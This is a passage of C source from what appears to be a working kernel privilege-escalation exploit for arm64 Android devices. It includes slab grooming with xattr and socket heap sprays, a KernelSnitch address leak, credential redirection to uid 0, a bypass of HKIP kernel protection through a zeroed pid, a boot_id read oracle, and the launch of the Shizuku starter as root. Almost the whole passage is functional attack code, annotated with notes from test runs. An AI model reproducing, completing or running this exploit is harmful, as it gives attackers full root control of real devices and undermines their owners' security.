    for (int i = 0; i < calls && i < XATTR_MAX_CALLS; i++) {
#ifdef GL_MEMFD_XATTR
        snprintf(name, sizeof name, "user.k%d", i);
        errno = 0;
        if (fsetxattr(g_memfd, name, payload, XATTR_PAYLOAD, 0) < 0) {
            if (i == 0)
                printf("[reclaim] fsetxattr(%s, %d bytes) -> errno=%d\n",
                       name, XATTR_PAYLOAD, errno);
            break;
        }
#else
        snprintf(name, sizeof name, "security.k%d", i);
        if (setxattr(g_xattr_path[i], name, payload, XATTR_PAYLOAD, 0) < 0)
            break;
#endif
        made++;
    }
    g_xattr_made = made;
    return made;
#endif
}

static int send_burst(const unsigned char *payload)
{
    unsigned socket_index = burst_index++ % SPRAY_SOCKS;
    int *pair = spray_sockets[1][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}

static int prefill_dma_cache(const unsigned char *payload)
{
#ifdef GL_SPRAY_ORDER3
    /* The prefill exists to warm dma-kmalloc-4k for the order-0 second spray.
     * With 32 KiB datagrams the allocations land in the page allocator instead,
     * so watching that cache can only time out -- measured on
     * gl-unixspray-r1, where the exploit gave up right after "before free". */
    (void)payload;
    return 0;
#endif
#ifdef GL_FIXED_GEOM
    /* No counters to watch: send the same upper bound the observing loop
     * already used.  The point of the prefill is to have dma-kmalloc-4k pages
     * ready for the second spray, not to hit an exact slab count. */
    for (int sends = 0; sends < 400; sends++)
        if (send_prefill(payload) < 0)
            return -1;
    return 400;
#else
    long initial_slabs = cache_slabs("dma-kmalloc-4k");
    if (initial_slabs < 0)
        return -1;

    for (int sends = 0; sends < 400; sends++) {
        if (send_prefill(payload) < 0)
            return -1;
        long current_slabs = cache_slabs("dma-kmalloc-4k");
        if (current_slabs < 0)
            return -1;
        if (current_slabs > initial_slabs) {
            for (int i = 0; i < 7; i++)
                if (send_prefill(payload) < 0)
                    return -1;
            return sends + 8;
        }
    }
    errno = ETIMEDOUT;
    return -1;
#endif
}

/* Pin every thread of `pid` to `cpu`.
 *
 * sched_setaffinity(pid) only affects the thread group leader, and the leaker
 * is a process with KS_THREADS pile threads.  Those threads migrate across all
 * vCPUs, and every CPU that runs a kernel thread while this mm is current picks
 * up an active_mm borrow, i.e. an extra mm_count reference.  free_mm() (and
 * with it the first free of the target slab, i.e. its freeze) runs on whichever
 * CPU performs the LAST mmdrop, so a single stray borrow moves the freeze off
 * the groom cpu and the drain there can never see the slab.
 *
 * Pinning every tid keeps the whole process -- including the final exit -- on
 * the groom cpu. */
static int count_threads(pid_t pid)
{
    char dir[64];
    DIR *d;
    struct dirent *de;
    int n = 0;

    snprintf(dir, sizeof(dir), "/proc/%d/task", (int)pid);
    d = opendir(dir);
    if (!d)
        return -1;
    while ((de = readdir(d)) != NULL) {
        char *end;
        (void)strtol(de->d_name, &end, 10);
        if (*de->d_name && !*end)
            n++;
    }
    closedir(d);
    return n;
}

static int pin_threads(pid_t pid, int cpu)
{
    char dir[64];
    DIR *d;
    struct dirent *de;
    int pinned = 0;

    snprintf(dir, sizeof(dir), "/proc/%d/task", (int)pid);
    d = opendir(dir);
    if (!d)
        return -1;
    while ((de = readdir(d)) != NULL) {
        char *end;
        long tid = strtol(de->d_name, &end, 10);
        if (!*de->d_name || *end)
            continue;
        cpu_set_t set;
        CPU_ZERO(&set);
        CPU_SET(cpu % CPU_SETSIZE, &set);
        if (sched_setaffinity((pid_t)tid, sizeof(set), &set) == 0)
            pinned++;
    }
    closedir(d);
    return pinned;
}

/* Runs in the live child once its creds have been redirected.  Its euid is 0
 * at that point, so the file is created with root ownership by an ordinary
 * unprivileged process. */
static int g_child_stat_fd = -1;   /* /proc/self/stat opened before any pid write */
static struct shared_result *g_gl_sh2;

#ifdef GL_SHIZUKU_STARTER
/* ---- Route A: spawn the Shizuku starter from the exploited child B -------
 *
 * B has pid/tgid == 0 (HKIP bypass), uid/euid/fsuid == 0, gid/sgid/egid == 0,
 * fsgid == 2000, caps == 0 and still carries the shell SELinux SID.  It must
 * not exec or exit itself (its mm carries the corrupted mm->owner/user_ns),
 * so it clone(CLONE_VM|SIGCHLD)s a child on a private static stack.  CLONE_VM
 * avoids dup_mm()/copy_page_range() on that mm; the child shares the address
 * space only until execve() switches it to a fresh mm (exec_mmap() mmput()s
 * the old one, B keeps it).
 *
 * The child uses raw syscalls only (no glibc locks/stdio): unblock signals,
 * setsid, /dev/null -> fd0, log -> fd1/fd2, close >=3, execve(starter,
 * {starter, "--apk=<apk>", NULL}, environ).
 *
 * HKIP: copy_process() calls hkip_check_xid_root() on B (pid==0 -> allow) and
 * hkip_init_task(p) on the child after alloc_pid(); hkip_init_task sets the
 * child's uid/gid root bits (its creds are uid/gid 0) via hkip_hvc4, so the
 * child's prepare_creds()/execve() HKIP checks pass with a nonzero pid.
 */
static char g_shizuku_apk[256];
static char g_shizuku_bin[256];
static char g_shizuku_log[160];
static char g_shizuku_apk_arg[300];
static char *g_shizuku_argv[3];
static unsigned char g_shizuku_stack[65536] __attribute__((aligned(16)));
static volatile int g_shizuku_child_pid;
static volatile int g_shizuku_child_stage;
static volatile int g_shizuku_exec_errno;

static inline long gl_raw_syscall6(long n, long a0, long a1, long a2,
                                   long a3, long a4, long a5)
{
    register long x0 asm("x0") = a0;
    register long x1 asm("x1") = a1;
    register long x2 asm("x2") = a2;
    register long x3 asm("x3") = a3;
    register long x4 asm("x4") = a4;
    register long x5 asm("x5") = a5;
    register long x8 asm("x8") = n;
    asm volatile("svc #0"
                 : "+r"(x0)
                 : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5), "r"(x8)
                 : "memory", "cc");
    return x0;
}

static __attribute__((noreturn, noinline)) void shizuku_child_main(void)
{
    unsigned long empty_mask = 0;
    g_shizuku_child_stage = 1;
    long pid = gl_raw_syscall6(SYS_getpid, 0, 0, 0, 0, 0, 0);
    g_shizuku_child_pid = (int)pid;
    /* B blocked all signals in its harden step; exec must not inherit that. */
    gl_raw_syscall6(SYS_rt_sigprocmask, SIG_SETMASK, (long)&empty_mask, 0,
                    8, 0, 0);
    /* B is a session leader, this child is not a pgrp leader -> new session */
    gl_raw_syscall6(SYS_setsid, 0, 0, 0, 0, 0, 0);
    long fd0 = gl_raw_syscall6(SYS_openat, AT_FDCWD, (long)"/dev/null",
                               O_RDONLY, 0, 0, 0);
    if (fd0 >= 0) {
        if (fd0 != 0)
            gl_raw_syscall6(SYS_dup3, fd0, 0, 0, 0, 0, 0);
        if (fd0 > 2)
            gl_raw_syscall6(SYS_close, fd0, 0, 0, 0, 0, 0);
    }
    if (g_shizuku_log[0]) {
        long lf = gl_raw_syscall6(SYS_openat, AT_FDCWD,
                                  (long)g_shizuku_log, O_WRONLY | O_APPEND,
                                  0, 0, 0);
        if (lf >= 0) {
            if (lf != 1)
                gl_raw_syscall6(SYS_dup3, lf, 1, 0, 0, 0, 0);
            if (lf != 2)
                gl_raw_syscall6(SYS_dup3, lf, 2, 0, 0, 0, 0);
            if (lf > 2)
                gl_raw_syscall6(SYS_close, lf, 0, 0, 0, 0, 0);
        }
    }
    for (int fd = 3; fd < 256; fd++)
        gl_raw_syscall6(SYS_close, fd, 0, 0, 0, 0, 0);
    g_shizuku_child_stage = 2;
    extern char **environ;
    long r = gl_raw_syscall6(SYS_execve, (long)g_shizuku_bin,
                             (long)g_shizuku_argv, (long)environ,
                             0, 0, 0);
    g_shizuku_exec_errno = (int)(-r);
    g_shizuku_child_stage = 3;
    {
        const char msg[] = "[shizuku] child: execve failed\n";
        gl_raw_syscall6(SYS_write, 2, (long)msg, (long)sizeof(msg) - 1,
                        0, 0, 0);
    }
    gl_raw_syscall6(SYS_exit_group, 126, 0, 0, 0, 0, 0);
    __builtin_unreachable();
}

/* Raw clone(CLONE_VM|SIGCHLD, stack_top): in the child the kernel returns to
 * the instruction after svc with x0=0 and sp=stack_top; we branch to
 * shizuku_child_main with the new stack (never touching B's stack frame). */
static __attribute__((noinline)) long shizuku_clone_vm(void *stack_top)
{
    register long x0 asm("x0") = (long)(CLONE_VM | SIGCHLD);
    register long x1 asm("x1") = (long)stack_top;
    register long x2 asm("x2") = 0;
    register long x3 asm("x3") = 0;
    register long x4 asm("x4") = 0;
    register long x8 asm("x8") = SYS_clone;
    register long x9 asm("x9") = (long)&shizuku_child_main;
    asm volatile(
        "svc #0\n\t"
        "cbnz x0, 1f\n\t"
        "mov sp, x1\n\t"
        "br x9\n\t"
        "1:\n\t"
        : "+r"(x0)
        : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x8), "r"(x9)
        : "memory", "cc");
    return x0;
}

/* Parent side, before any groom: resolve the Shizuku starter and apk paths.
 * Device: `pm path moe.shizuku.privileged.api` (parent is still shell uid
 * 2000) and <dirname(apk)>/lib/arm64/libshizuku.so; QEMU build overrides via
 * GL_SHIZUKU_DEFAULT_APK/BIN or env.  Also pre-create the dedicated log file
 * 0666 (the starter's post-exec fsgid is 0, so it relies on the world-write
 * bit; the directory itself only has --x for other). */
static void shizuku_resolve_paths(void)
{
    const char *apk = getenv("GL_STARTER_APK");
    const char *bin = getenv("GL_STARTER_BIN");
    const char *logp = getenv("GL_SHIZUKU_LOG");
    if (apk && *apk) {
        snprintf(g_shizuku_apk, sizeof(g_shizuku_apk), "%s", apk);
    } else {
#ifdef GL_SHIZUKU_DEFAULT_APK
        snprintf(g_shizuku_apk, sizeof(g_shizuku_apk), "%s",
                 GL_SHIZUKU_DEFAULT_APK);
#else
        FILE *pp = popen("pm path moe.shizuku.privileged.api", "r");
        if (pp) {
            char line[512];
            while (fgets(line, sizeof(line), pp)) {
                char *nl = strchr(line, '\n');
                if (nl)
                    *nl = 0;
                if (strncmp(line, "package:", 8) == 0) {
                    snprintf(g_shizuku_apk, sizeof(g_shizuku_apk), "%s",
                             line + 8);
                    break;
                }
            }
            pclose(pp);
        }
#endif
    }
    if (bin && *bin) {
        snprintf(g_shizuku_bin, sizeof(g_shizuku_bin), "%s", bin);
    } else {
#ifdef GL_SHIZUKU_DEFAULT_BIN
        snprintf(g_shizuku_bin, sizeof(g_shizuku_bin), "%s",
                 GL_SHIZUKU_DEFAULT_BIN);
#else
        char dir[256];
        snprintf(dir, sizeof(dir), "%s", g_shizuku_apk);
        char *slash = strrchr(dir, '/');
        if (slash)
            *slash = 0;
        snprintf(g_shizuku_bin, sizeof(g_shizuku_bin),
                 "%s/lib/arm64/libshizuku.so", dir);
#endif
    }
    if (logp && *logp)
        snprintf(g_shizuku_log, sizeof(g_shizuku_log), "%s", logp);
    else
        snprintf(g_shizuku_log, sizeof(g_shizuku_log), "%s",
                 "/data/local/tmp/gl-shizuku.log");
    int afd = open(g_shizuku_log, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (afd >= 0) {
        (void)fchmod(afd, 0666);
        close(afd);
    }
    printf("[shizuku] resolve: apk=%s (R_OK=%d) bin=%s (X_OK=%d) log=%s (ok=%d)\n",
           g_shizuku_apk, access(g_shizuku_apk, R_OK),
           g_shizuku_bin, access(g_shizuku_bin, X_OK), g_shizuku_log,
           afd >= 0);
    fflush(stdout);
}

static void shizuku_publish_paths(struct shared_result *s)
{
    if (!s)
        return;
    snprintf(s->shizuku_apk, sizeof(s->shizuku_apk), "%s", g_shizuku_apk);
    snprintf(s->shizuku_bin, sizeof(s->shizuku_bin), "%s", g_shizuku_bin);
    snprintf(s->shizuku_log, sizeof(s->shizuku_log), "%s", g_shizuku_log);
    __atomic_store_n(&s->shizuku_ready, 1, __ATOMIC_RELEASE);
}

/* Runs in B (inside gl_proof_signal after the proof file is written). */
static void shizuku_spawn_from_B(void)
{
    if (g_gl_sh2 && __atomic_load_n(&g_gl_sh2->shizuku_ready,
                                    __ATOMIC_ACQUIRE)) {
        snprintf(g_shizuku_apk, sizeof(g_shizuku_apk), "%s",
                 g_gl_sh2->shizuku_apk);
        snprintf(g_shizuku_bin, sizeof(g_shizuku_bin), "%s",
                 g_gl_sh2->shizuku_bin);
        snprintf(g_shizuku_log, sizeof(g_shizuku_log), "%s",
                 g_gl_sh2->shizuku_log);
    }
    if (!g_shizuku_bin[0] || !g_shizuku_apk[0]) {
        printf("[shizuku] B: no starter paths -> parking\n");
        fflush(stdout);
        return;
    }
    snprintf(g_shizuku_apk_arg, sizeof(g_shizuku_apk_arg), "--apk=%s",
             g_shizuku_apk);
    g_shizuku_argv[0] = g_shizuku_bin;
    g_shizuku_argv[1] = g_shizuku_apk_arg;
    g_shizuku_argv[2] = NULL;
    g_shizuku_child_pid = 0;
    g_shizuku_child_stage = 0;
    g_shizuku_exec_errno = 0;
    printf("[shizuku] B: spawning starter bin=%s apk=%s log=%s\n",
           g_shizuku_bin, g_shizuku_apk, g_shizuku_log);
    fflush(stdout);
    void *stack_top = (void *)(((uintptr_t)g_shizuku_stack +
                                sizeof(g_shizuku_stack)) & ~(uintptr_t)15);
    long cpid = shizuku_clone_vm(stack_top);
    if (cpid <= 0) {
        printf("[shizuku] B: clone(CLONE_VM) failed rc=%ld errno=%d\n",
               cpid, errno);
        fflush(stdout);
        return;
    }
    printf("[shizuku] B: cloned child pid=%ld\n", cpid);
    fflush(stdout);
    for (int i = 0; i < 100; i++) {
        int status = 0;
        long w = gl_raw_syscall6(SYS_wait4, cpid, (long)&status, WNOHANG,
                                 0, 0, 0);
        if (w == cpid) {
            int ex = (status & 0x7f) == 0;
            printf("[shizuku] B: starter reaped status=%#x exited=%d code=%d "
                   "signaled=%d sig=%d stage=%d exec_errno=%d\n",
                   status, ex, ex ? ((status >> 8) & 0xff) : -1, !ex,
                   !ex ? (status & 0x7f) : 0, g_shizuku_child_stage,
                   g_shizuku_exec_errno);
            fflush(stdout);
            return;
        }
        if (w < 0 && w != -EINTR) {
            printf("[shizuku] B: wait4 rc=%ld\n", w);
            fflush(stdout);
            break;
        }
        long ts[2] = {0, 100000000};
        gl_raw_syscall6(SYS_nanosleep, (long)ts, 0, 0, 0, 0, 0);
    }
    printf("[shizuku] B: starter still running after 10s (pid=%ld stage=%d "
           "exec_errno=%d)\n", cpid, g_shizuku_child_stage,
           g_shizuku_exec_errno);
    fflush(stdout);
}
#endif /* GL_SHIZUKU_STARTER */

static void gl_proof_signal(int sig)
{
	static const char *paths[] = {
		"/tmp/proof-uid0.txt", "/proof-uid0.txt", "/data/local/tmp/proof-uid0.txt"
	};
	char buf[256];
	int n = snprintf(buf, sizeof(buf),
			 "MARK_UID0 uid=%d euid=%d pid=%d\n",
			 (int)getuid(), (int)geteuid(), (int)getpid());
	int first_ok = -1;
	(void)sig;
	/* HKIP gate: before claiming success, force one syscall that traverses a
	 * root-owned inode.  acl_permission_check() calls hkip_check_uid_root/
	 * gid_root BEFORE security_inode_permission() (fs/namei.c:303-310 vs
	 * :462), so a root cred with a non-zero pid and no HKIP root bit is
	 * killed by force_sig(SIGKILL) inside this open -- before the gate line
	 * or MARK_UID0 can be printed.  A pid==0 task passes through
	 * hkip_get_task_bit()'s def_value=true.  The open result is NOT the
	 * verdict (SELinux may deny it after the HKIP check); we only record it.
	 * Skipped when getuid()!=0 (cred swap did not happen), so a missing gate
	 * line is itself a failure signal. */
	int gate_fd = -2;       /* -2: gate skipped (getuid()!=0) */
	int gate_errno = 0;
	if (getuid() == 0) {
		errno = 0;
		gate_fd = open("/proc/self/stat", O_RDONLY | O_CLOEXEC);
		gate_errno = errno;
		if (gate_fd >= 0)
			close(gate_fd);
		char gl[192];
		int gn = snprintf(gl, sizeof(gl),
				  "[proof] hkip-gate open(/proc/self/stat)=%d "
				  "errno=%d getuid=%d euid=%d\n",
				  gate_fd, gate_errno, (int)getuid(), (int)geteuid());
		(void)!write(1, gl, (size_t)gn);
	}
	/* SELinux-independent channel: publish the gate result and the real
	 * uid/euid into the parent-shared page.  If HKIP killed B inside the
	 * open above, this code never runs and stage stays 0.  The parent, still
	 * shell-SID/uid2000, reads stage==1 (ACQUIRE) and prints the marker on
	 * its own stdout, so B's possibly denied stdout/file writes cannot hide
	 * a successful pid0 gate + credential swap. */
	if (g_gl_sh2) {
		__atomic_store_n(&g_gl_sh2->kernel_proof_uid,
				 (int)getuid(), __ATOMIC_RELAXED);
		__atomic_store_n(&g_gl_sh2->kernel_proof_euid,
				 (int)geteuid(), __ATOMIC_RELAXED);
		__atomic_store_n(&g_gl_sh2->kernel_proof_gate_fd,
				 gate_fd, __ATOMIC_RELAXED);
		__atomic_store_n(&g_gl_sh2->kernel_proof_gate_errno,
				 gate_errno, __ATOMIC_RELAXED);
		__atomic_store_n(&g_gl_sh2->kernel_proof_stage, 1,
				 __ATOMIC_RELEASE);
	}
	/* Diagnostic only: /proc/self/stat's Pid comes from the struct pid bound
	 * to the proc inode (its number never changes when task->pid/tgid are
	 * zeroed), so this is NOT a readback of the HKIP index field.  The real
	 * readback is the boot_id oracle in the parent (HKIP-PID0-VERIFY). */
	if (g_child_stat_fd >= 0) {
		char sb[512];
		lseek(g_child_stat_fd, 0, SEEK_SET);
		ssize_t sn = read(g_child_stat_fd, sb, sizeof(sb) - 1);
		if (sn > 0) {
			sb[sn] = 0;
			char *sp = sb;
			while (*sp == ' ')
				sp++;
			char *se = sp;
			while (*se && *se != ' ' && *se != '\n')
				se++;
			char line[160];
			int m = snprintf(line, sizeof(line),
				"[proof] self-stat Pid=%s (getpid()=%d)\n",
				*sb && sp != se ? sp : "?", (int)getpid());
			(void)!write(1, line, (size_t)m);
		}
	}
	/* Always announce on the console first: that alone proves uid 0 code
	 * execution even if no filesystem path is writable. */
	(void)!write(1, buf, (size_t)n);
	for (unsigned i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
		char t[160];
		int tt;
		errno = 0;
		int fd = open(paths[i], O_WRONLY | O_CREAT | O_TRUNC, 0644);
		tt = snprintf(t, sizeof(t), "[proof] open %s -> %d errno=%d\n",
			      paths[i], fd, errno);
		(void)!write(1, t, (size_t)tt);
		if (fd >= 0) {
			ssize_t w = write(fd, buf, (size_t)n);
			close(fd);
			(void)w;
			if (first_ok < 0)
				first_ok = (int)i;
			break;
		}
	}
	{
		char line[128];
		int m = snprintf(line, sizeof(line), "[proof] wrote path#%d (uid=%d)\n",
				 first_ok, (int)getuid());
		(void)!write(1, line, (size_t)m);
	}
#ifdef GL_SHIZUKU_STARTER
	if (getuid() == 0) {
		shizuku_spawn_from_B();
	} else {
		const char m2[] = "[shizuku] B: getuid!=0, not spawning\n";
		(void)!write(1, m2, sizeof(m2) - 1);
	}
#endif
#ifdef GL_CHAIN_CRED
	/* H3 (review): the credential chain leaves the boot_id oracle's collateral
	 * write in mm->owner's neighbourhood; tearing the mm down (exit_mm ->
	 * fput(exe_file)) could then act on that value, so park instead of
	 * exiting.  The proof file has already been written. */
	for (;;)
		pause();
#endif
	_exit(first_ok >= 0 ? 0 : 1);
}

/* gate_rd >= 0: block on read(gate_rd) until the parent releases the gate
 * (a pipe is used because parent and child have different mm_structs, so a
 * futex on the shared page would not share a key).  The child widens its CPU
 * affinity FIRST so the blocked waiter does not compete with the parent's
 * CPU2 fork burst, keeps only gate_rd across the inherited-fd sweep, and
 * treats EOF as failure.  gate_rd < 0 keeps the old shared->go spin. */
static void ks_child_widen_cpus(void)
{
    cpu_set_t all;
    long n = sysconf(_SC_NPROCESSORS_ONLN);
    CPU_ZERO(&all);
    for (long i = 0; i < n && i < CPU_SETSIZE; i++)
        CPU_SET((int)i, &all);
    if (n > 0)
        sched_setaffinity(0, sizeof(all), &all);
}

static int start_ksnitch_child(struct shared_result *shared,
                               const char *range_start, const char *range_end,
                               struct proc_ref *process, int live_child,
                               int gate_rd)
{
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        if (gate_rd >= 0) {
            ks_child_widen_cpus();
            child_close_inherited_fds_except(gate_rd);
            char c = 0;
            ssize_t r;
            do {
                r = read(gate_rd, &c, 1);
            } while (r < 0 && errno == EINTR);
            close(gate_rd);
            if (r != 1 || c != 'x')
                _exit(2);
        } else {
            child_close_inherited_fds();
            /* The groom pins every child to one cpu (SLUB's frozen list is
             * per-cpu, so a slab frozen on cpu A is invisible to the drain on
             * cpu B).  The leaker is the one exception: KernelSnitch's pile
             * needs the whole machine, and cramming 1024 threads onto one vCPU
             * was measured to collapse the channel.  Undo the pin here only. */
            ks_child_widen_cpus();
            while (!__atomic_load_n(&shared->go, __ATOMIC_ACQUIRE))
                sched_yield();
        }
        char *arguments[] = {"ksnitch", (char *)range_start,
                             (char *)range_end, NULL};
        ksnitch_set_shared_result(&shared->mm, &shared->state);
        /* Retry the leak in-process: one KernelSnitch run succeeds about two
         * times in three, and a failed run is cheap to repeat (the pile is
         * rebuilt).  Three attempts take the per-leak odds from ~0.67 to ~0.96,
         * which compounds across the two/three leaks the chain needs. */
        int status = -1;
        for (int att = 1; att <= GL_KS_ATTEMPTS; att++) {
            __atomic_store_n(&shared->state, 0, __ATOMIC_RELEASE);
            status = ksnitch_main(3, arguments);
            if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 1) {
                if (att > 1) {
                    printf("[ks] leak succeeded on attempt %d\n", att);
                    fflush(stdout);
                }
                break;
            }
            fprintf(stderr, "[ks] leak attempt %d/%d failed, retrying\n",
                    att, GL_KS_ATTEMPTS);
            fflush(stderr);
        }
        /* -1 is only the transient of a failed internal attempt.  Always
         * publish a terminal failure once the loop is over, so the parent
         * never mistakes the retry gap for the end of the child's work. */
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) != 1)
            __atomic_store_n(&shared->state, status == 0 ? -2 : -3,
                             __ATOMIC_RELEASE);

        /* Do NOT exit here when the leak succeeded.
         *
         * The whole point of the leak is that the leaker's mm_struct stays
         * allocated: the reclaim needs that exact object's slab to survive
         * until it can be discarded at a chosen moment.  Calling _exit() right
         * after the leak destroys the mm immediately, so every later step works
         * on a dangling pointer -- which is exactly what the kpageflags
         * measurements showed ("BASELINE ... flags=0x400 slab=no": the target
         * page was already a buddy page while the leaker was supposedly still
         * holding it, and its whole PFN neighbourhood was non-slab as well).
         *
         * So on success the child parks itself and keeps its mm alive.  The
         * parent kills it at the moment it wants the slab released, which is
         * the intended discard trigger. */
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 1) {
            /* Judgement fd for the pid=0 bypass: opened while this task still
             * has a pid, read after the HKIP index field is zeroed. */
            if (g_child_stat_fd < 0)
                g_child_stat_fd = open("/proc/self/stat",
                                       O_RDONLY | O_CLOEXEC);
            /* Park, but keep polling: once the parent has redirected this
             * process's creds it raises state to 2, and this process then
             * writes the proof file as uid 0.
             *
             * A signal cannot be used for that: after the redirect this
             * process's real uid is 0, so the uid-2000 parent gets EPERM from
             * kill() -- measured on gl-cred-r26, which escalated correctly but
             * could not wake the child ("proof file not found errno=2"). */
            for (;;) {
                /* Hardening handshake: only the live child B (the one whose
                 * creds are later redirected) is hardened, and only when the
                 * parent is about to start the chain.  The target leaker A
                 * keeps its re-armed PDEATHSIG and is reclaimed by an
                 * explicit SIGKILL.
                 *
                 * Order matters: harden_req is checked BEFORE state==2.
                 * Once the parent requests this, its next action is write1;
                 * any chain failure from then on parks the parent (never
                 * exits) so this child is not orphaned with pid 0. */
                if (live_child &&
                    __atomic_load_n(&shared->harden_req,
                                    __ATOMIC_ACQUIRE) &&
                    __atomic_load_n(&shared->harden_status,
                                    __ATOMIC_ACQUIRE) == 0) {
                    errno = 0;
                    int p1 = prctl(PR_SET_PDEATHSIG, 0, 0, 0, 0);
                    int e1 = errno;
                    errno = 0;
                    pid_t s2 = setsid();
                    int e2 = errno;
                    sigset_t all;
                    sigfillset(&all);
                    errno = 0;
                    int s3 = sigprocmask(SIG_BLOCK, &all, NULL);
                    int e3 = errno;
                    int ok = (p1 == 0 && s2 >= 0 && s3 == 0);
                    printf("[ks] live-child harden: prctl=%d(errno=%d) "
                           "setsid=%d(errno=%d) sigmask=%d(errno=%d) -> %s\n",
                           p1, e1, (int)s2, e2, s3, e3,
                           ok ? "OK" : "FAILED");
                    fflush(stdout);
                    __atomic_store_n(&shared->harden_status,
                                     ok ? 1 : -1, __ATOMIC_RELEASE);
                }
                if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 2)
                    gl_proof_signal(0);
                usleep(2000);
            }
        }
        _exit(status);
    }

    process->pid = pid;
#ifdef GL_NO_SHRINK
    /* Do not open /proc/<leaker>/mem here.
     *
     * That fd is inherited by every process forked afterwards (the 994 wave
     * children), so the leaker's mm_count never reaches zero and its mm_struct
     * object is never freed -- the target slab then keeps one live object and
     * can never be emptied (gl-ns-r19: the free of the other 32 objects went
     * into the target page, objects_partial 488 -> 456, but slabs did not
     * move).  The drain path releases the slab by killing the task, so the fd
     * is not needed at all. */
    process->mem_fd = -1;
#else
    process->mem_fd = open_mem(pid);
    if (process->mem_fd < 0) {
        int saved_errno = errno;
        kill(pid, SIGKILL);
        waitpid(pid, NULL, 0);
        process->pid = -1;
        errno = saved_errno;
        return -1;
    }
#endif
    if (gate_rd < 0)
        __atomic_store_n(&shared->go, 1, __ATOMIC_RELEASE);
    return 0;
}

__attribute__((noinline))
static void wait_for_gdb_mm(struct shared_result *shared)
{
    printf("[gdb] waiting for host to set target mm; target_pid=%d shared=%p\n",
           g_target_pid, (void *)shared);
    uint64_t start = probe_now_ms();
    while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
           probe_now_ms() - start < 180000)
        usleep(10000);
}

static void close_all_sockets(void)
{
#ifdef GL_R6_CAPTURE_PREP
    for (unsigned i = 0; i < GL_R6_WARM_PAIRS; i++) {
        if (r6_warm[i][0] >= 0) close(r6_warm[i][0]);
        if (r6_warm[i][1] >= 0) close(r6_warm[i][1]);
        r6_warm[i][0] = r6_warm[i][1] = -1;
    }
    if (r6_seed[0] >= 0) close(r6_seed[0]);
    if (r6_seed[1] >= 0) close(r6_seed[1]);
    r6_seed[0] = r6_seed[1] = -1;
    if (r6_seeddummy[0] >= 0) close(r6_seeddummy[0]);
    if (r6_seeddummy[1] >= 0) close(r6_seeddummy[1]);
    r6_seeddummy[0] = r6_seeddummy[1] = -1;
    if (r6_cap[0] >= 0) close(r6_cap[0]);
    if (r6_cap[1] >= 0) close(r6_cap[1]);
    r6_cap[0] = r6_cap[1] = -1;
    for (int i = 0; i < r6_drain_n && i < GL_R6_DRAIN_PAIRS_MAX; i++) {
        if (r6_drain[i][0] >= 0) close(r6_drain[i][0]);
        if (r6_drain[i][1] >= 0) close(r6_drain[i][1]);
        r6_drain[i][0] = r6_drain[i][1] = -1;
    }
    if (g_r6_a_path_fd >= 0) close(g_r6_a_path_fd);
    g_r6_a_path_fd = -1;
    for (int i = 0; i < GL_R6_REF_COUNT; i++) {
        if (g_r6_ref_path_fd[i] >= 0) close(g_r6_ref_path_fd[i]);
        g_r6_ref_path_fd[i] = -1;
    }
    for (int i = 0; i < GL_R6_BALLAST_REF; i++) {
        if (g_r6_ballast_path_fd[i] >= 0) close(g_r6_ballast_path_fd[i]);
        g_r6_ballast_path_fd[i] = -1;
    }
#else
    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            close(spray_sockets[kind][i][0]);
            close(spray_sockets[kind][i][1]);
        }
#endif
}

/* Read the first 8 bytes of the address /proc/sys/kernel/random/boot_id now
 * points at.  proc_do_uuid() formats the 16 bytes it reads as
 * xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx, in memory order, so the first 8 bytes
 * are the first 16 hex digits.  With &random_table[5].data pointed at
 * mm + 0x318 this yields mm->owner, i.e. our task_struct, without any read
 * primitive other than this file. */
static uint64_t g_gl_init_cred;
/* Live child used as the credential target.  The mm the groom reclaims belongs
 * to the leaker it has to kill, so that mm's owner is a dead task; this child
 * is leaked separately and stays parked. */
static uint64_t g_gl_mm_b;
static long g_zone0;
/* Ballast children, kept so the fixed-geometry path can use them as the
 * prefill/drain vehicle after the target page is frozen. */
static struct proc_ref *g_ballast;
static size_t g_ballast_n;
/* Padding children (fixed-geometry path).  They are ours, so they must be part
 * of the tight-empty release: if one landed in the target slab it pins that
 * slab forever (measured: exactly 4 objects left over in gl-dsym-r13). */
static struct proc_ref *g_pad;
static size_t g_pad_n;
/* Burn phase (fixed-geometry path): children forked before the live child so
 * the mm cache's node partial list -- which holds pages with OTHER processes'
 * mm_structs -- is consumed.  A page taken from that list can never be emptied
 * (the foreign objects stay), so the target slab has to come from a fresh slab
 * handed out by the buddy allocator. */
static struct proc_ref *g_burn;
static size_t g_burn_n;
/* Slot of the leaked object inside its order-3 slab, from the leak itself.
 * Without slab counters this is the only way to know which of our children
 * share the target slab. */
static long g_gl_slot = -1;
static int g_gl_pid_b = -1;

static int bootid_first_qword(uint64_t *out)
{
	char buf[64];
	unsigned char v[16];
	int fd, k = 0, hi = -1;
	ssize_t n;

	fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = '\0';
	for (int i = 0; buf[i] && k < 16; i++) {
		int c = buf[i], d;
		if (c >= '0' && c <= '9')
			d = c - '0';
		else if (c >= 'a' && c <= 'f')
			d = c - 'a' + 10;
		else if (c >= 'A' && c <= 'F')
			d = c - 'A' + 10;
		else
			continue;
		if (hi < 0) {
			hi = d;
		} else {
			v[k++] = (unsigned char)((hi << 4) | d);
			hi = -1;
		}
	}
	if (k < 8)
		return -1;
	*out = 0;
	for (int i = 0; i < 8; i++)
		*out |= (uint64_t)v[i] << (8 * i);
	return 0;
}

#ifdef GL_CAPTURE_OWNER
#ifndef GL_R6_CAPTURE_PREP
